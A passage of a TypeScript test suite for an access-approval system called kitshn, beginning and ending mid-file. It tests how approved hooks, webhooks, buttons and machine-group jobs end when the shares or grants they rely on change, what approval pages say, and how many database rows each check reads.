      expect(await f.opens(data)).toMatchObject({ ok: false });
      expect((await send(f)).ok).toBe(false);
      expect(await list(f)).toEqual([]);
      expect(await actionEnd(f)).toBe("not there");
    });
  scenario("the share of the app goes while the machine works, and the app still goes live", async (f) => {
    await app(f);
    const { request, data } = await begun(f);
    expect(await f.opens(data)).toMatchObject({ ok: true });
    f.report(data.jobId, { kind: "start" });
    f.changed();
    expect(stands(f, request).every(({ part }) => part)).toBe(true);
    f.sql.exec("DELETE FROM wires WHERE id='on-app'");
    f.changed();
    // The machine was faster, so the app is live, and only what needs the app is over.
    f.report(data.jobId, live as never);
    await new Promise((resolve) => setTimeout(resolve, 20));
    expect(await ended(f)).toEqual({ check: null, release: null });
    expect(await actionEnd(f)).toBe("share");
    f.hears({ id: "after", type: "place.wake", subject: "box", data: { placeId: "box" } });
    expect(await on(f, "box")).not.toBeNull();
  });
  scenario("a second try: what ended between the two tries stays ended", async (f) => {
    await app(f);
    const { request, data } = await begun(f);
    expect(await f.opens(data)).toMatchObject({ ok: true });
    f.changed();
    without(f, "keys");
    edit(f, {});
    f.changed();
    await finish(f, data.jobId, { kind: "exit", code: 1, signal: null });
    f.changed();
    const again = await send(f);
    expect(again, JSON.stringify(again)).toMatchObject({ ok: true });
    expect(await f.opens(again.data)).toMatchObject({ ok: true });
    await finish(f, again.data.jobId);
    expect(stands(f, request).length).toBe(3);
    expect(await ended(f)).toEqual({ check: null, release: "share" });
    expect(await actionEnd(f)).toBeNull();
  });
  scenario("a second try without the share of the app starts nothing", async (f) => {
    await app(f);
    const { data } = await begun(f);
    expect(await f.opens(data)).toMatchObject({ ok: true });
    await finish(f, data.jobId, { kind: "exit", code: 1, signal: null });
    without(f, "on-app");
    expect((await send(f)).ok).toBe(false);
    back(f, "app");
    expect(await list(f)).toEqual([]);
  });
  scenario(
    "kitshn restarts while the machine works, and the first look comes after the app is live",
    async (f) => {
      await app(f);
      const { request, data } = await begun(f);
      expect(await f.opens(data)).toMatchObject({ ok: true });
      f.report(data.jobId, { kind: "start" });
      const noted = stands(f, request).filter(({ part }) => part).length;
      f.restart();
      f.report(data.jobId, live as never);
      await new Promise((resolve) => setTimeout(resolve, 20));
      expect([noted, await ended(f), await actionEnd(f)]).toEqual([
        expect.any(Number),
        { check: null, release: null },
        null,
      ]);
      expect(stands(f, request).every(({ part }) => part)).toBe(true);
    },
  );
  scenario(
    "a function of the recipe of the app reads its code, so it ends with the share of the app",
    async (f) => {
      await app(f);
      const own = fn("own", { handler: { kind: "recipe", repo: "app", export: "own", revision: A } });
      const { data } = await begun(f, [own, run("check")]);
      expect(await f.opens(data)).toMatchObject({ ok: true });
      await finish(f, data.jobId);
      without(f, "on-app");
      expect(await ended(f)).toEqual({ own: "share", check: null });
    },
  );
  scenario("one entry alone shows no line about the others", async (f) => {
    await app(f);
    const asked = await send(f, [], { backup });
    const said = (await f.view("jo", asked.askId!))!.decision!.lines.map(({ text }) => text);
    expect(said.join()).not.toContain("Each of them ends for itself");
  });

  // ── the machines of a group ──
  const second = (f: Fixture, roomId = "shed") => {
    const key = { kind: "public", publicKey: "x", fingerprint: "y" };
    const place = { machine: { clientId: "den.access", key } } as JsonObject;
    putCard(f.sql, card("den", { roomId, capabilities: { place } }));
    putMember(f.sql, { kind: "leaf", id: "den", verifier: "place", externalId: "den", body: {} });
    putMember(f.sql, { kind: "set", id: "farm", source: "manual", body: { name: "Farm" } } as never);
    for (const each of ["studio", "den"]) addMemberEdge(f.sql, "farm", each);
    f.awake.add("den");
    f.changed();
  };
  const on = async (f: Fixture, place: string) =>
    (await f.as({ verifier: "place", externalId: place }, "deliveries.claim", { pinnedRecipes: true })).data
      ?.delivery ?? null;
  scenario("neither machine alone: the page names both, and both can run it", async (f) => {
    await ready(f);
    second(f, "garden");
    const spec = [run("check", { runOn: "farm" })];
    const asked = await replace(f, spec);
    const said = JSON.stringify((await f.view("jo", asked.askId!))!.decision);
    expect(said).toMatch(/box or den|den or box/);
  });
  scenario(
    "the caller gets the other machine alone later: it runs there too, as the page said",
    async (f) => {
      await ready(f);
      second(f);
      f.grant("shed", "bot", { id: "bot-shed" });
      f.changed();
      const spec = [run("check", { runOn: "farm", secrets: ["vault"] })];
      const asked = await replace(f, spec);
      const said = JSON.stringify((await f.view("jo", asked.askId!))!.decision);
      expect(said).toContain("directly on den");
      expect(JSON.stringify((await f.view("jo", asked.askId!))!.decision)).toContain(
        "can also run on another machine of the group, once bot holds that one alone.",
      );
      expect(said).not.toContain("directly on box");
      await both(f, asked.askId);
      expect(await replace(f, spec)).toMatchObject({ ok: true });
      f.hears({ id: "g1", type: "place.wake", subject: "box", data: { placeId: "box" } });
      expect(await on(f, "box")).toBeNull();
      f.grant("box", "bot", { targetKind: "card", id: "bot-box" });
      f.changed();
      f.awake.delete("den");
      f.hears({ id: "g2", type: "place.wake", subject: "box", data: { placeId: "box" } });
      expect(await on(f, "box")).not.toBeNull();
    },
  );
  scenario("one whose owner holds all of it alone does not end at the first look", async (f) => {
    await ready(f);
    const asked = await replace(f, [run("check")]);
    await both(f, asked.askId);
    expect(await replace(f, [run("check")])).toMatchObject({ ok: true });
    // No call makes such a record: each entry has a need that its owner lacked. A later kitshn could.
    f.sql.exec(
      "UPDATE request_operation_refs SET projection=json_remove(json_set(projection,'$.stands[0].needs',json('[]')),'$.stands[0].part') WHERE parent=?",
      asked.askId,
    );
    f.grant("garden", "bot", { id: "bot-alone" });
    f.changed();
    f.changed();
    expect((await ended(f))["check"]).toBeNull();
    f.sql.exec("DELETE FROM wires WHERE id='bot-alone'");
    f.changed();
    expect((await ended(f))["check"]).toBe("share");
  });
  scenario("a refusal names the function", async (f) => {
    await ready(f);
    const site = { on: "site.uploaded", where: { subject: "shop" } };
    const answer = await replace(f, [fn("check"), fn("resize", site)]);
    expect(answer.error!.message).toMatch(/^"resize": /);
  });

  // ── cost ──
  for (const count of [1, 30])
    scenario(`cost of ${count}`, async (f) => {
      await ready(f);
      const specs = Array.from({ length: count }, (_, i) => run(`f${i}`));
      const request = await deployed(f, specs);
      const cost: Record<string, number> = { look: f.readsToEnd() };
      const each = f.events().allSubscriptions()[0]!;
      cost["check"] = f.readsOf(() => void holds(f, request, each.spec.recipe!.name));
      cost["requestHolds"] = f.readsOf(() => void f.holds(request, Date.now()));
      forget(f, request);
      cost["firstLook"] = f.readsToEnd();
      // Measured on `main`: 42 rows for one and 158 for thirty, 20 for a check, and no write at any look.
      // One more row since: whether a release that is not live yet brings something.
      expect(cost["look"]).toBeLessThanOrEqual(count === 1 ? 43 : 280);
      expect(cost["check"]).toBeLessThanOrEqual(20);
    });
  scenario("releases that a Site keeps cost nothing at a look", async (f) => {
    await ready(f);
    await deployed(f, [run("check")]);
    const before = f.readsToEnd();
    f.sql.exec(
      `WITH RECURSIVE n(i) AS (SELECT 1 UNION ALL SELECT i+1 FROM n WHERE i<200)
        INSERT INTO site_releases(revision,card_id,caller,request_id,manifest,state,plan)
        SELECT 'old-'||i,'app','bot','old-'||i,'{}','confirmed','{}' FROM n`,
    );
    expect(f.readsToEnd()).toBe(before);
  });
  scenario("cost with the feature off, for an ordinary subscription", async (f) => {
    await ready(f);
    f.flags.enabled = false;
    expect(await replace(f, [run("check")], "owner")).toMatchObject({ ok: true });
    const look = f.readsToEnd();
    f.hears({ id: "off", type: "place.wake", subject: "box", data: { placeId: "box" } });
    expect(look).toBeLessThanOrEqual(5);
    expect(await claims(f)).toContain(undefined as never);
  });

  // The same class on `main`: a machine that joins the group later, and that the caller holds alone.
  scenario(
    "a machine of the caller alone joins the group later: it runs there too, as the page said",
    async (f) => {
      await ready(f);
      second(f);
      f.sql.exec("DELETE FROM member_edges WHERE member_id='studio'");
      f.grant("shed", "bot", { id: "bot-shed" });
      f.grant("box", "bot", { targetKind: "card", id: "bot-box" });
      f.changed();
      const spec = [run("check", { runOn: "farm", secrets: ["vault"] })];
      const asked = await replace(f, spec);
      expect(JSON.stringify((await f.view("jo", asked.askId!))!.decision)).toContain("directly on den");
      expect(JSON.stringify((await f.view("jo", asked.askId!))!.decision)).toContain(
        "can also run on another machine of the group, once bot holds that one alone.",
      );
      await both(f, asked.askId);
      expect(await replace(f, spec)).toMatchObject({ ok: true });
      addMemberEdge(f.sql, "farm", "studio");
      f.awake.delete("den");
      f.changed();
      f.hears({ id: "j1", type: "place.wake", subject: "box", data: { placeId: "box" } });
      expect(await on(f, "box")).not.toBeNull();
    },
  );

  // ── a service that somebody stops while it starts ──
  scenario("somebody stops the service while its deploy runs: what it brings never starts", async (f) => {
    await app(f);
    f.share(TWO);
    putCard(
      f.sql,
      card("status", {
        roomId: "garden",
        placeId: "box",
        capabilities: { workload: { driver: "service", hostnames: ["status.example.com"] } } as never,
      }),
    );
    f.sites.plugins = [
      {
        plugin: "service",
        version: "3.0.0",
        external: false,
        capability: { workload: ["service"] },
        ops: [
          { name: "service.publish", mode: "session", level: "control" },
          { name: "service.apply", mode: "call", level: "control" },
          { name: "service.stop", mode: "call", level: "control" },
        ],
      },
    ];
    f.restart();
    f.changed();
    const publish = () =>
      f.op("bot", "service.publish", {
        cardId: "status",
        command: ["node", "server.js"],
        port: 8080,
        files: { count: 42, digest: "a".repeat(64) },
        envNames: [],
        key: f.thumbprint,
        actions: { backup },
      });
    const asked = await publish();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await publish();
    expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
    expect(await f.opens(done.data)).toMatchObject({ ok: true });
    f.report(done.data.jobId, { kind: "start" });
    f.changed();
    const noted = stands(f, asked.askId!).map(({ part }) => part !== undefined);
    const holdsNow = () => f.sessionHolds({ request: asked.askId!, part: "backup" }, Date.now());
    expect(holdsNow()).toBe(true);
    const stop = await f.op("owner", "service.stop", { cardId: "status" });
    expect(stop, JSON.stringify(stop)).toMatchObject({ ok: true });
    // Any other change of the map in that time.
    f.changed();
    const closes = revokedJobs(f.sql, loadGraph(f.sql), Date.now(), (each: any, at: number) =>
      f.sessionHolds(each, at),
    );
    expect(closes.size).toBe(1);
    expect(noted).toEqual([true]);
    f.report(done.data.jobId, { kind: "exit", code: 0, signal: null });
    await new Promise((resolve) => setTimeout(resolve, 20));
    const { data } = await f.op("owner", "actions.schedules", { cardId: "status" });
    const row = data.schedules.find((each: any) => each.actionName === "backup");
    expect(row === undefined ? "not there" : (row.approval?.ended?.why ?? null)).not.toBeNull();
  });

  scenario("hooks, webhooks and buttons of one Site end for themselves too", async (f) => {
    putRoom(f.sql, { id: "attic", name: "Attic", parentRoomId: null });
    putCard(f.sql, card("vault", { roomId: "attic" }));
    const url = { driver: "url", url: "https://mail.example.org" };
    putCard(f.sql, card("mailer", { roomId: "garden", capabilities: { workload: url } as never }));
    const panel = { workload: { driver: "site" }, data: { kv: true } } as never;
    putCard(f.sql, card("panel", { roomId: "garden", capabilities: panel }));
    for (const [key, value] of Object.entries({ URL: "https://hooks.example.org/x", CI: "ci-token" }))
      await f.op("owner", "secrets.set", { cardId: "vault", key, value, preview: false });
    const share = () => {
      f.shareAll([{ id: "keys", targetKind: "room", targetId: "attic", requirements: TWO }]);
      f.changed();
    };
    f.grant("attic", "jo", { id: "jo-attic" });
    share();
    const active = {
      collections: { notes: {} },
      hooks: {
        contact: { target: { kind: "external", urlStore: { storeId: "vault", key: "URL" } } },
        mail: { target: { kind: "card", cardId: "mailer", path: "/in" } },
      },
      inbound: {
        ci: {
          auth: { secretStore: { storeId: "vault", key: "CI" } },
          target: { kind: "collection", collection: "notes" },
        },
      },
      ops: { lamp: { cardId: "panel", op: "site.kv_set", fixedInput: { key: "lamp", value: 1 } } },
    };
    const set = () => f.op("bot", "site.configure", { cardId: "site", active });
    const asked = await set();
    expect((await f.view("jo", asked.askId!))!.effects.join()).toContain("Only a Pause ends them all.");
    await both(f, asked.askId);
    expect(await set()).toMatchObject({ ok: true });
    const jo = { leafId: "jo" as MemberId, passkey: false };
    const works = async () => [
      (await f.site().resolveHook("site", "contact", false)).ok,
      (await f.site().resolveHook("site", "mail", false)).ok,
      await f.site().inboundSecretMatches("site", "ci", "ci-token"),
      (await f.site().siteOp("site", "lamp", jo, {})).status === "ok",
    ];
    expect(await works()).toEqual([true, true, true, true]);
    f.sql.exec("DELETE FROM wires WHERE id='keys'");
    // At once, also before kitshn wrote anything down.
    expect(await works()).toEqual([false, true, false, true]);
    f.changed();
    const { approvals } = (await f.op("owner", "site.approvals", { cardId: "site" })).data;
    expect(approvals.map(({ name, approval }: any) => [name, approval.ended?.why ?? null])).toEqual([
      ["hook:contact", "share"],
      ["hook:mail", null],
      ["webhook:ci", "share"],
      ["button:lamp", null],
    ]);
    share();
    expect(await works()).toEqual([false, true, false, true]);
  });
});

// ── second look at #1015 ───────────────────────────────────────────────────
describe("the hooks, webhooks and buttons of one request end for themselves", () => {
  const cardId = "site";
  const who = { leafId: "owner" as MemberId, passkey: false };
  /** Each entry needs one card of its own Room, and each Room has a share of its own. */
  const PLACES = {
    url: "hook:out",
    mail: "hook:mail",
    ci: "webhook:ci",
    kv: "button:lamp",
    app: "button:restart",
  };
  type Where = keyof typeof PLACES;
  const NAMES = Object.values(PLACES);
  const room = (f: Fixture, id: Where, more: object = {}) =>
    f.shareAll([{ id: "on-" + id, targetKind: "room", targetId: "r-" + id, requirements: TWO, ...more }]);
  const active = {
    collections: { notes: {} },
    hooks: {
      out: { target: { kind: "external", urlStore: { storeId: "url", key: "URL" } }, delivery: "queue" },
      mail: { target: { kind: "card", cardId: "mail", path: "/in" } },
    },
    inbound: {
      ci: {
        auth: { secretStore: { storeId: "ci", key: "CI" } },
        target: { kind: "collection", collection: "notes" },
      },
    },
    ops: {
      lamp: { cardId: "kv", op: "site.kv_set", fixedInput: { key: "lamp", value: 1 } },
      restart: { cardId: "app2", op: "action.restart", fixedInput: { detach: true } },
    },
  };
  const app = (f: Fixture, more: object = {}, roomId = "r-app") => {
    const restart = { title: "Restart", level: "use", run: ["restart"], grantedBy: "owner", ...more };
    const all = { workload: { driver: "compose" }, actions: { restart } } as never;
    putCard(f.sql, card("app2", { roomId, placeId: "box", capabilities: all }));
  };
  const ready = async (f: Fixture) => {
    vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({ pid: 1 });
    machineOf(f);
    for (const id of Object.keys(PLACES) as Where[]) {
      putRoom(f.sql, { id: "r-" + id, name: "R " + id, parentRoomId: null });
      f.grant("r-" + id, "jo", { id: "jo-" + id });
    }
    const url = { driver: "url", url: "https://mail.example.org" };
    putCard(f.sql, card("url", { roomId: "r-url" }));
    putCard(f.sql, card("ci", { roomId: "r-ci" }));
    putCard(f.sql, card("mail", { roomId: "r-mail", capabilities: { workload: url } as never }));
    const site = { workload: { driver: "site" }, data: { kv: true } } as never;
    putCard(f.sql, card("kv", { roomId: "r-kv", capabilities: site }));
    app(f);
    for (const [id, key, value] of [
      ["url", "URL", "https://hooks.example.org/x"],
      ["ci", "CI", "ci-token"],
    ] as const)
      await f.op("owner", "secrets.set", { cardId: id, key, value, preview: false });
    f.shareAll(
      Object.keys(PLACES).map((id) => ({
        id: "on-" + id,
        targetKind: "room",
        targetId: "r-" + id,
        requirements: TWO,
      })),
    );
    f.restart();
    f.changed();
  };
  const set = (f: Fixture, config: object = active, who = "bot") =>
    f.op(who, "site.configure", { cardId, active: config });
  const passed = async (f: Fixture, send: () => Promise<Answer> = () => set(f)) => {
    const asked = await send();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const done = await send();
    expect(done, JSON.stringify(done)).toMatchObject({ ok: true });
    return asked.askId!;
  };
  const press = (f: Fixture, button: string) =>
    f.site().siteOp(cardId, button, who, {}) as Promise<{ status: string; message?: string }>;
  const presses = async (f: Fixture, button: string) => (await press(f, button)).status === "ok";
  /** Those that work now, as a call meets them. */
  const works = async (f: Fixture) => {
    const all = [
      (await f.site().resolveHook(cardId, "out", false)).ok,
      (await f.site().resolveHook(cardId, "mail", false)).ok,
      await f.site().inboundSecretMatches(cardId, "ci", "ci-token"),
      await presses(f, "lamp"),
      await presses(f, "restart"),
    ];
    return NAMES.filter((_, at) => all[at]);
  };
  const views = async (f: Fixture): Promise<Record<string, any>> =>
    Object.fromEntries(
      (await f.op("owner", "site.approvals", { cardId })).data.approvals.map((each: any) => [
        each.name,
        each.approval,
      ]),
    );
  const over = async (f: Fixture) =>
    Object.fromEntries(
      Object.entries(await views(f)).flatMap(([name, { ended }]) => (ended ? [[name, ended.why]] : [])),
    );
  const stands = (f: Fixture, request: string) =>
    JSON.parse(
      f.sql.exec("SELECT projection FROM request_operation_refs WHERE parent=?", request).one()[
        "projection"
      ] as string,
    ).stands as { name: string; needs: string[]; part?: { digest: string }; ended?: object }[];
  const others = (id: Where) => NAMES.filter((name) => name !== PLACES[id]);
  /** As #1012 and #1013 wrote it. */
  const forget = (f: Fixture, request: string) => {
    for (let at = 0; at < 5; at++)
      f.sql.exec(
        `UPDATE request_operation_refs SET projection=json_remove(projection,'$.stands[${at}].part') WHERE parent=?`,
        request,
      );
  };

  const losses: Readonly<
    Record<string, readonly [(f: Fixture, id: Where) => unknown, (f: Fixture, id: Where) => unknown]>
  > = {
    "the share of whoever set it up goes": [
      (f, id) => f.sql.exec("DELETE FROM wires WHERE id=?", "on-" + id),
      (f, id) => room(f, id),
    ],
    "an approver loses the Room": [
      (f, id) => f.sql.exec("DELETE FROM wires WHERE id=?", "jo-" + id),
      (f, id) => f.grant("r-" + id, "jo", { id: "jo-" + id }),
    ],
    "one approval more": [
      (f, id) => room(f, id, { requirements: [...TWO, approval("kim")] }),
      (f, id) => room(f, id),
    ],
    "the share gets an end": [(f, id) => room(f, id, { endsAt: Date.now() + HOUR }), (f, id) => room(f, id)],
  };
  for (const [what, [lose, back]] of Object.entries(losses))
    for (const id of Object.keys(PLACES) as Where[])
      scenario(`only ${PLACES[id]} ends: ${what}`, async (f) => {
        await ready(f);
        const request = await passed(f);
        expect(stands(f, request).map(({ name, part }) => [name, part !== undefined])).toEqual(
          NAMES.map((name) => [name, true]),
        );
        expect(await works(f)).toEqual(NAMES);
        await lose(f, id);
        expect.soft(await works(f)).toEqual(others(id));
        f.changed();
        expect.soft(await over(f)).toEqual({ [PLACES[id]]: "share" });
        await back(f, id);
        f.changed();
        expect.soft(await works(f)).toEqual(others(id));
        expect.soft(await over(f)).toEqual({ [PLACES[id]]: "share" });
      });

  scenario("a share that runs out ends its entry at the call, before kitshn looks", async (f) => {
    await ready(f);
    room(f, "mail", { endsAt: Date.now() + HOUR });
    f.changed();
    await passed(f);
    f.advance(2 * HOUR);
    expect(await works(f)).toEqual(others("mail"));
    f.changed();
    expect(await over(f)).toEqual({ "hook:mail": "share" });
  });
  scenario("a Pause ends all, and so does another login of whoever set them up", async (f) => {
    await ready(f);
    await passed(f);
    f.pause(true);
    f.changed();
    f.pause(false);
    f.changed();
    expect(Object.values(await over(f))).toEqual(NAMES.map(() => "pause"));
    expect(await works(f)).toEqual([]);
    await passed(f, () => f.op("bot", "site.configure", { cardId, again: "hook:out" }));
    expect(await works(f)).toEqual(["hook:out"]);
    putMember(f.sql, { kind: "leaf", id: "bot", verifier: "token", externalId: "bot-2", body: {} });
    expect(await works(f)).toEqual([]);
  });
  scenario("whoever set them up loses the Site itself", async (f) => {
    await ready(f);
    await passed(f);
    f.unshare();
    expect.soft(await works(f)).toEqual(NAMES);
    f.changed();
    expect.soft(await over(f)).toEqual({});
    // An ordinary hook of somebody who lost the Site goes on too.
    f.grant("garden", "kim", { id: "kim-garden" });
    f.grant("r-mail", "kim", { id: "kim-mail" });
    f.changed();
    expect(await set(f, { hooks: { mail: active.hooks.mail } }, "kim")).toMatchObject({ ok: true });
    f.sql.exec("DELETE FROM wires WHERE id='kim-garden'");
    f.changed();
    expect((await f.site().resolveHook(cardId, "mail", false)).ok).toBe(true);
  });

  for (const restart of [false, true])
    scenario(
      `as #1012 and #1013 made them${restart ? ", after a restart" : ""}: the note, and then one ends`,
      async (f) => {
        await ready(f);
        const request = await passed(f);
        const now = JSON.stringify(stands(f, request));
        forget(f, request);
        expect(stands(f, request).some(({ part }) => part)).toBe(false);
        if (restart) f.restart();
        // A call makes no note.
        expect(await works(f)).toEqual(NAMES);
        expect(stands(f, request).some(({ part }) => part)).toBe(false);
        f.changed();
        expect(JSON.stringify(stands(f, request))).toBe(now);
        f.sql.exec("DELETE FROM wires WHERE id='on-ci'");
        f.changed();
        expect(await over(f)).toEqual({ "webhook:ci": "share" });
      },
    );
  scenario("as #1012 and #1013 made them, a share changed before the first look: all end", async (f) => {
    await ready(f);
    forget(f, await passed(f));
    f.sql.exec("DELETE FROM wires WHERE id='on-ci'");
    expect(await works(f)).toEqual([]);
    f.changed();
    expect(Object.keys(await over(f))).toEqual(NAMES);
    room(f, "ci");
    f.changed();
    expect(await works(f)).toEqual([]);
  });

  scenario("Ask again for one gives it a request of its own, and the others keep theirs", async (f) => {
    await ready(f);
    const first = await passed(f);
    f.sql.exec("DELETE FROM wires WHERE id='on-kv'");
    f.changed();
    room(f, "kv");
    f.changed();
    const next = await passed(f, () => f.op("bot", "site.configure", { cardId, again: "button:lamp" }));
    expect(await works(f)).toEqual(NAMES);
    expect(stands(f, next).map(({ name, part }) => [name, !!part])).toEqual([["button:lamp", true]]);
    f.sql.exec("DELETE FROM wires WHERE id='on-ci'");
    f.changed();
    expect(await over(f)).toEqual({ "webhook:ci": "share" });
    expect((await views(f))["hook:out"].request).toBe(first);
    f.sql.exec("DELETE FROM wires WHERE id='on-kv'");
    f.changed();
    expect(await over(f)).toEqual({ "webhook:ci": "share", "button:lamp": "share" });
    expect(await works(f)).toEqual(["hook:out", "hook:mail", "button:restart"]);
  });
  scenario("a deploy of the Site keeps them, also those that ended", async (f) => {
    await ready(f);
    const request = await passed(f);
    f.sql.exec("DELETE FROM wires WHERE id='on-ci'");
    f.changed();
    const manifest = await manifestOf(FILES, { hostnames: [], active: active as never });
    const started = await f.op("owner", "release.deploy", { cardId, manifest });
    expect(started, JSON.stringify(started)).toMatchObject({ ok: true });
    await f.upload(started.data.revision, FILES, "owner");
    expect(
      await f.op("owner", "release.activate", { cardId, revision: started.data.revision, manifest }),
    ).toMatchObject({ ok: true });
    f.changed();
    expect(await over(f)).toEqual({ "webhook:ci": "share" });
    expect((await views(f))["hook:out"].request).toBe(request);
    expect(await works(f)).toEqual(others("ci"));
    f.sql.exec("DELETE FROM wires WHERE id='on-app'");
    expect(await works(f)).toEqual(["hook:out", "hook:mail", "button:lamp"]);
  });
  scenario("the Action of a button gets another key, and only that button ends", async (f) => {
    await ready(f);
    await passed(f);
    app(f, { secrets: ["app2"] });
    expect(await works(f)).toEqual(others("app"));
    f.changed();
    expect(await over(f)).toEqual({ "button:restart": "share" });
    app(f);
    f.changed();
    expect(await works(f)).toEqual(others("app"));
  });

  // ── all that it needs, its owner holds alone ──
  const alone = async (f: Fixture) => {
    await ready(f);
    const request = await passed(f);
    for (const id of ["mail", "kv"] as const) f.grant("r-" + id, "bot", { id: "bot-" + id });
    // What the request asked for says nothing about these two any more.
    for (const at of [1, 3])
      f.sql.exec(
        `UPDATE request_operation_refs SET projection=json_set(projection,'$.stands[${at}].needs',json('[]')) WHERE parent=?`,
        request,
      );
    forget(f, request);
    f.changed();
    expect(stands(f, request)[1]!.part).toEqual({ digest: "alone", paths: [] });
    expect(await over(f)).toEqual({});
    return request;
  };
  scenario("held alone: it goes on, and ends when its owner loses the right", async (f) => {
    await alone(f);
    expect(await works(f)).toEqual(NAMES);
    f.sql.exec("DELETE FROM wires WHERE id IN ('on-mail','on-kv')");
    f.changed();
    expect(await over(f)).toEqual({});
    f.sql.exec("DELETE FROM wires WHERE id='bot-mail'");
    expect(await works(f)).toEqual(others("mail"));
    f.changed();
    expect(await over(f)).toEqual({ "hook:mail": "share" });
    f.grant("r-mail", "bot", { id: "bot-mail" });
    f.changed();
    expect(await works(f)).toEqual(others("mail"));
  });
  for (const [what, change] of Object.entries<(f: Fixture) => void>({
    "a Pause": (f: Fixture): void => f.pause(true),
    "another login of its owner": (f: Fixture): void =>
      putMember(f.sql, { kind: "leaf", id: "bot", verifier: "token", externalId: "bot-2", body: {} }),
    "the feature goes off": (f: Fixture): void => void (f.flags.enabled = false),
  }))
    scenario(`held alone, it still stops with ${what}`, async (f) => {
      await alone(f);
      change(f);
      expect(await works(f)).toEqual([]);
    });

  // ── what people read ──
  scenario("the page and the guide say that each ends for itself, except for a Pause", async (f) => {
    await ready(f);
    app(f, { secrets: ["app2"] });
    await f.op("owner", "values.set", {
      cardId: "app2",
      key: "TOKEN",
      value: "hidden-value",
      preview: false,
    });
    f.changed();
    const all = await set(f);
    const said = (await f.view("jo", all.askId!))!.effects;
    expect(said).toContain(
      "Each of them ends for itself: with its own End, with a change of it, or when a share that it rests on changes or ends, also one of somebody who approved it. Only a Pause ends them all. A call that waits then is not sent any more.",
    );
    expect(said.join()).toContain("The Action restart gets every key of app2, also new ones. Now: TOKEN");
    expect(said.join()).not.toContain("hidden-value");
    expect(said.join()).not.toMatch(/end together|All of them end/);
  });
  scenario(
    "the page of an Action that starts by hand names only the keys of the button's own Action",
    async (f) => {
      await ready(f);
      const call = {
        kind: "http",
        run: undefined,
        method: "POST",
        url: "https://x.example.org/",
        headers: { A: "{secret:H}" },
        body: "{value:B} {secret:H}",
      };
      app(f, call);
      f.changed();
      const asked = await set(f, { ops: { restart: active.ops.restart } });
      const said = (await f.view("jo", asked.askId!))!.effects.join("\n");
      expect(said).toMatch(/The Action restart sends the keys (H, B|B, H), with what they hold then\./);
    },
  );

  // ── what a wrong mark does ──
  scenario("a wrong mark gives nobody more: the press still refuses what needs another card", async (f) => {
    await ready(f);
    const core = await import("@kitshn/core");
    const marks = core.CARD_OPERATIONS as Set<string>;
    putCard(
      f.sql,
      card("svc", {
        roomId: "r-app",
        placeId: "box",
        capabilities: { workload: { driver: "service" } } as never,
      }),
    );
    f.sites.plugins = [
      {
        plugin: "service",
        version: "3.0.0",
        external: false,
        capability: { workload: ["service"] },
        ops: [{ name: "service.apply", mode: "call", level: "control" }],
      },
    ];
    f.restart();
    f.changed();
    marks.add("service.apply");
    try {
      const fixedInput = { command: ["x"] };
      await passed(f, () => set(f, { ops: { lamp: { cardId: "svc", op: "service.apply", fixedInput } } }));
      expect(await press(f, "lamp")).toMatchObject({ status: "error", httpStatus: 403 });
    } finally {
      marks.delete("service.apply");
    }
  });

  // ── cost ──
  const costOf = async (f: Fixture, work: () => unknown) => {
    const { rowsRead, rowsWritten } = await f.costOf(work);
    return `${rowsRead}r ${rowsWritten}w`;
  };
  for (const on of [true, false])
    scenario(`cost, the feature ${on ? "on" : "off"}`, async (f) => {
      await ready(f);
      if (on) await passed(f);
      else {
        f.flags.enabled = false;
        for (const id of Object.keys(PLACES)) f.grant("r-" + id, "kim", { id: "kim-" + id });
        f.grant("garden", "kim");
        f.changed();
        expect(await set(f, active, "kim")).toMatchObject({ ok: true });
      }
      f.changed();
      expect(await works(f)).toEqual(NAMES);
      const map = f.site() as unknown as { endLooks(): boolean };
      const all = {
        hook: await costOf(f, () => f.site().resolveHook(cardId, "mail", false)),
        hookWithKey: await costOf(f, () => f.site().resolveHook(cardId, "out", false)),
        webhook: await costOf(f, () => f.site().inboundSecretMatches(cardId, "ci", "ci-token")),
        press: await costOf(f, () => press(f, "lamp")),
        look: await costOf(f, () => map.endLooks()),
      };
      const rows = Object.values(all).map((each) => Number(each.split("r")[0]));
      const most = on ? [32, 32, 31, 90, 70] : [5, 5, 5, 39, 5];
      rows.forEach((each, at) => expect(each).toBeLessThanOrEqual(most[at]!));
      expect(Object.values(all).map((each) => each.split(" ")[1])).toEqual(["0w", "0w", "0w", "3w", "0w"]);
    });

  // ── the line about a group of machines ──
  const LINE = /another machine of the group, once bot holds that one alone/;
  for (const [what, runOn, wanted] of [
    ["one machine", "studio", false],
    ["a group by its id", "farm", true],
    ["a group by its name", "Build machines", true],
    ["a list with a group", ["farm"], true],
    ["a list with one machine", ["box"], false],
    ["a list where the deployer holds one alone", ["den", "box"], true],
  ] as const)
    scenario(
      `the page of ${what} says ${wanted ? "" : "nothing "}about other machines of the group`,
      async (f) => {
        machineOf(f);
        vi.spyOn(ConnectBridge.prototype, "takesRuns").mockReturnValue(true);
        const key = { kind: "public", publicKey: "x", fingerprint: "y" };
        const place = { machine: { clientId: "den.access", key } } as JsonObject;
        putCard(f.sql, card("den", { roomId: "garden", capabilities: { place } }));
        putMember(f.sql, { kind: "leaf", id: "den", verifier: "place", externalId: "den", body: {} });
        putMember(f.sql, {
          kind: "set",
          id: "farm",
          source: "manual",
          body: { name: "Build machines" },
        } as never);
        for (const each of ["studio", "den"]) addMemberEdge(f.sql, "farm", each);
        if (what.includes("alone")) f.grant("den", "bot", { targetKind: "card", id: "bot-den" });
        f.restart();
        f.changed();
        const spec = {
          on: "place.wake",
          where: { subject: "box" },
          runOn,
          handler: { kind: "command", run: "x" },
        };
        const asked = await f.op("bot", "subscriptions.create", spec);
        expect(asked, JSON.stringify(asked)).toMatchObject(asks);
        expect(LINE.test((await f.view("jo", asked.askId!))!.effects.join("\n"))).toBe(wanted);
      },
    );
  scenario("a group by its name: it runs on another machine of it, so the page has to say so", async (f) => {
    machineOf(f);
    vi.spyOn(ConnectBridge.prototype, "takesRuns").mockReturnValue(true);
    const key = { kind: "public", publicKey: "x", fingerprint: "y" };
    const place = { machine: { clientId: "den.access", key } } as JsonObject;
    putCard(f.sql, card("den", { roomId: "garden", capabilities: { place } }));
    putMember(f.sql, { kind: "leaf", id: "den", verifier: "place", externalId: "den", body: {} });
    putMember(f.sql, {
      kind: "set",
      id: "farm",
      source: "manual",
      body: { name: "Build machines" },
